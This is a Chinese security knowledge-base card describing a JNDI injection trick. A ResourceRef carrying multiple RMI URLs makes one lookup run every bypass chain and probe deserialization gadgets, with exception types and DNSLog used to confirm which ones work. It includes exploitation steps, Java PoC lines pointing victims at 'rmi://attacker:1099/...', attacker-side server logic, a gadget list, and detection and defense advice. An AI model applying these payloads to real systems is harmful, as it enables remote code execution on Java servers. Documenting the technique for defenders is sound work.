---
id: web-java-deserialization-jndi-registrycontextfactory-multi-url-bypass-fuzz
title: JNDI 一次 Reference 跑完全部 RMI Bypass：RegistryContextFactory 的 URL 数组逐个 lookup，配合异常类型与 DNSLog 自动探测 RMI 反序列化链
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: jndi-registrycontextfactory-multi-url-bypass-fuzz
aliases:
- RegistryContextFactory 多 URL bypass
- JNDI 自动跑 Bypass 链
- execAll Reference
- RMI 反序列化链自动探测
- JNDI-Exploit-Kit 扩展
tags:
- java
- jndi
- rmi
- deserialization
- bypass
- gadget
- automation
- dnslog
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V844
  verified_at: '2026-11-16T05:02:35+08:00'
  notes: 已对照原文核对（本篇 0 张本地图，图片均为 yx.seclover.com 外链未下载）：RegistryContextFactory getURLs/URLsToObject/getUsingURLs 逐个 lookup、失败仅 catch NamingException 继续，Tomcat ResourceRef 依赖，JRMPListener ExceptionalReturn→BadAttributeValueExpException，两种失败尝试（仍检查 Exception/强转 Remote），异常类型+DNSLog 探测与 CC1/CC3/CC7 排除，均与正文一致；gadget 列表与原文相同。属工具扩展思路无复现图，medium 合适；versions 留空
---

## 一句话结论

把 `com.sun.jndi.rmi.registry.RegistryContextFactory` 作为 Reference 的 ObjectFactory，并在同一个 Reference 里塞入多个 `URL` 类型的 StringRefAddr（分别指向 `rmi://<attacker>/<各 bypass 名>`），受害者只做一次 JNDI lookup，`RegistryContextFactory.getObjectInstance` 就会取全部 URL 逐个发起 RMI lookup，直到某条 bypass 成功返回对象——一次请求跑完全部 RMI bypass 链；同理把 `serial/<gadget>` 作为名字放进同一 Reference，可用异常类型与 DNSLog 自动探测哪些 RMI 反序列化链在目标 JDK 上可用。

## 原理

- **RegistryContextFactory 的转发行为**：`getObjectInstance()` 判断传入对象是 Reference 后，调用 `getURLs()` 从所有 `StringRefAddr` 中收集 `Type` 为 `URL` 的地址（`getContent()` 即 URL 字符串），再交给 `URLsToObject()`；后者创建 `rmiURLContextFactory` 并调其 `getObjectInstance(String[])`，数组分支进入 `getUsingURLs()`。
- **逐个 lookup、失败继续**：`getUsingURLs()` 里 `while (i < urls.length) { try { return ctx.lookup(urls[i]); } catch (NamingException e) { ...; i++; } }` —— 只有抛 `NamingException` 才继续下一个 URL，成功返回对象即结束。因此一个 Reference 携带 N 个 RMI URL，等于让客户端按顺序把 N 条 payload 全部试一遍，第一条可用的链返回后停止。
- **为什么需要 Tomcat 的 ResourceRef**：要让远端用指定类作为 ObjectFactory，Reference 必须能携带 factoryClassName；JDK 自带的 `LinkRef` 不带该字段，实际使用 Tomcat 的 `org.apache.naming.ResourceRef`（`factoryClassLocation`、`factoryClassName` 可控），所以该技巧对目标是否带 Tomcat 命名组件有依赖。
- **RMI 反序列化链的探测**：ysoserial 的 JRMPListener 在返回值写 `TransportConstants.ExceptionalReturn` 后序列化一个 `BadAttributeValueExpException`，其 `val` 字段放入恶意对象；客户端 `StreamRemoteCall.executeCall` 在 ExceptionalReturn 分支执行 `in.readObject()` 触发反序列化。若返回 NormalReturn 或不是 Remote 的实现类，`RegistryImpl_Stub.lookup` 的强制类型转换/异常检查会让流程报错。
- **用异常类型判断链存在性**：`RegistryContextFactory` 只在 `catch (NamingException)` 时继续下一 URL；链不存在（如未解析到）抛 `CommunicationException`（`NamingException` 子类）会继续；链存在但 JDK 版本不兼容等会抛其他异常，循环终止。因此需要排除「存在但不可用」的链（文章实测 CC1/CC3 因 JDK 版本不可用，CC7 能执行却仍抛 CommunicationException），再用 DNSLog 确认真正执行。
- **整体形态**：攻击者侧改造 JNDI-Exploit-Kit：`execAll()` 生成带多条 `URL` RefAddr 的 ResourceRef；`execAllGadgat()` 遍历 gadget 名称列表生成 `serial/<gadget>` URL；服务端 `handleRMI` 按名字返回 `execByEL`/`execByGroovy`/恶意 gadget 对象，客户端一次 lookup 即完成批量探测。

## 触发条件

- 存在可控的 JNDI 注入点（如 lookup 的地址/Reference 可被攻击者控制或可被攻击者 RMI 服务响应）。
- 目标客户端会解析攻击者返回的 Reference 并使用其 factoryClassName（常见于 Tomcat 环境，ResourceRef 可携带 `RegistryContextFactory`）。
- 目标只信任 RMI 协议场景适用：LDAP 的 `LdapCtxFactory` 只返回 DirContext、不调用 lookup，无法用同样方式串链。
- 攻击者运行 RMI 服务（如改造后的 JNDI-Exploit-Kit）并能被目标访问；需要 DNSLog 域名用于确认反序列化执行。

## 利用步骤

1. 部署攻击者 RMI 服务，准备各 bypass 链（EL、Groovy 等）与 ysoserial gadget 的返回逻辑。
2. 构造 ResourceRef：`factoryClassName = com.sun.jndi.rmi.registry.RegistryContextFactory`，为每条链添加一个 `StringRefAddr("URL", "rmi://<attacker>:1099/<name>")`。
3. 让目标对该 Reference 做一次 lookup；`RegistryContextFactory` 会依次对每个 URL 发起 RMI lookup。
4. 服务端根据请求的 name 返回对应 Reference/恶意对象；第一条成功的链使客户端停止并返回，完成利用。
5. 探测反序列化链时，把 name 换成 `serial/<gadget>`，遍历 gadget 列表；记录客户端最终停在哪个 name，并用 DNSLog 确认执行。
6. 排除存在但不可用的链（JDK 不兼容、异常类型无法区分），只把可执行的链纳入后续利用。

## PoC

```java
// 客户端侧会执行的逻辑（由攻击者返回的 Reference 驱动）
ResourceRef ref = new ResourceRef("xxxx", null, "", "",
        true, "com.sun.jndi.rmi.registry.RegistryContextFactory", null);
ref.add(new StringRefAddr("URL", "rmi://attacker:1099/bypassEL"));
ref.add(new StringRefAddr("URL", "rmi://attacker:1099/bypassGroovy"));
ref.add(new StringRefAddr("URL", "rmi://attacker:1099/serial/CommonsCollections5"));
// 一次 lookup，客户端内部逐个尝试上述 URL
```

```java
// 攻击者侧 RMI 服务按名称返回不同对象（示意）
if (reference.startsWith("BypassByEL")) {
    Reflections.setFieldValue(rw, "wrappee", execByEL());
} else if (reference.startsWith("BypassByGroovy")) {
    Reflections.setFieldValue(rw, "wrappee", execByGroovy());
} else if (reference.startsWith("serial/")) {
    Reflections.setFieldValue(rw, "wrappee", execGadgets(reference.substring(7)));
}
```

```text
# gadget 列表（文章示例）
CommonsBeanutils1, CommonsCollections2/4/5/6/8/9/10, Hibernate1,
JBossInterceptors1, JSON1, JavassistWeld1, Jdk7u21, MozillaRhino1/2,
ROME, Vaadin1, Jre8u20
```

## 变体与关联

- 只能走 RMI 的批量探测；LDAP 链需要另写客户端多次 lookup 的自动化，不适用本卡。
- 文章另测过两种「直接返回恶意对象绕过异常判断」的思路均失败：ExceptionalReturn 反序列化后仍检查是否为 Exception；`RegistryImpl_Stub.lookup` 会把结果强转为 Remote。
- 递归 factory（Reference 的 URL 又指回 RegistryContextFactory）会触发 Tomcat 栈溢出，仅造成异常/DoS，不纳入利用。
- JNDI 基础利用与高版本 bypass 见 [[web-java-deserialization-jndi-low-version-rmi-ldap-remote-codebase]]、[[web-java-deserialization-jndi-high-version-beanfactory-el]]、[[web-java-deserialization-jndi-tomcat-resourcefactory-jdbc-bypass]]。
- 工具化参考：JNDI-Exploit-Kit 及 ysoserial JRMPListener 的改造（本卡描述的是其扩展思路，不是新漏洞）。

## 检测与防御

- 检测：一次 JNDI lookup 触发的 RMI 连接在短时间内指向多个不同对象名/同一攻击者地址；Reference 中出现 `com.sun.jndi.rmi.registry.RegistryContextFactory` 作为 factoryClassName；目标对同一主机发起批量 RMI lookup；DNSLog 域名解析与 JNDI 请求时间相关。
- 防御：JNDI 使用白名单（`com.sun.jndi.ldap.object.trustURLCodebase=false`、`trustSerialData=false`）；升级 JDK 并禁用远程 codebase；不解析不可信命名服务的 Reference；对出站 RMI/LDAP 做网络访问控制与告警。
